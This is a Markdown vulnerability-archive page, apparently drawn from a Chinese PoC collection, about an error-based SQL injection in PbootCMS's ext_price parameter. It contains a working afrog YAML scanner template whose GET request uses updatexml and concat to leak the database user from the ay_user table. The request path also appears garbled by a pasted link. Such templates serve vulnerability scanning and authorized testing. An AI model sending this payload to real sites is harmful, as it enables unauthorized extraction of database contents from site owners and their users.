---
title: 'pbootcms-ext-price-sql-injection: PbootCMS ext_price SQL 注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: pbootcms
product: PbootCMS ext_price
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/pbootcms-ext-price-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/QweTYWbGbM06a9ZIM-dR-_HAra-DdsQsfF6KkvfdxufXGsQTU8K5sXlioci1HJEqKVgpicgNtW0a7a6yqCGk170Wah8xETJhMHXU5itbuBJmiBx5ldGghw
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/PbootCMS%20ext_price%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/PbootCMS-ext_price-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/advisories/GHSA-hxqf-qrp4-9h3r
- https://vuldb.com/vuln/313236
- https://github.com/pbootcmspro/PbootCMS/issues/22
- https://blog.csdn.net/qq_35938621/article/details/125765663
---

# pbootcms-ext-price-sql-injection: PbootCMS ext_price SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QweTYWbGbM06a9ZIM-dR-_HAra-DdsQsfF6KkvfdxufXGsQTU8K5sXlioci1HJEqKVgpicgNtW0a7a6yqCGk170Wah8xETJhMHXU5itbuBJmiBx5ldGghw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PbootCMS ext_price
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PbootCMS 存在SQL注入漏洞。通过漏洞可获取数据库敏感信息.漏洞影响:PbootCMS < 1.2.1 app="PBOOTCMS"

## PoC

```yaml
id: pbootcms-ext-price-sql-injection

info:
  name: PbootCMS ext_price SQL 注入漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |-
    PbootCMS 存在SQL注入漏洞。通过漏洞可获取数据库敏感信息.漏洞影响:PbootCMS < 1.2.1  app="PBOOTCMS"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/PbootCMS%20ext_price%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: pbootcms,pboot,sqli
  created: 2023/06/15

rules:
  r0:
    request:
      method: GET
      path: /index.php/Index?ext_price%3D1/**/and/**/updatexml(1,concat(0x7e,(SELECT/**/distinct/**/concat(0x23,user(),0x23)/**/FROM/**/ay_user/**/limit/**/0,1),0x7e),1));%23=123](http://127.0.0.1/PbootCMS/index.php/Index?ext_price%3D1/**/and/**/updatexml(1,concat(0x7e,(SELECT/**/distinct/**/concat(0x23,user(),0x23)/**/FROM/**/ay_user/**/limit/**/0,1),0x7e),1));%23=123)
    expression: response.status == 200 && response.body.bcontains(b'XPATH syntax error') && response.body.bcontains(b'执行SQL发生错误')
expression: r0()
```

独立文件：[`pocs/2025/2025_pbootcms-ext-price-sql-injection-pbootcms-ext-price-sql-注入漏洞.yaml`](../../pocs/2025/2025_pbootcms-ext-price-sql-injection-pbootcms-ext-price-sql-注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/pbootcms-ext-price-sql-injection.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/PbootCMS%20ext_price%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/PbootCMS-ext_price-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/advisories/GHSA-hxqf-qrp4-9h3r
- https://vuldb.com/vuln/313236
- https://github.com/pbootcmspro/PbootCMS/issues/22
- https://blog.csdn.net/qq_35938621/article/details/125765663
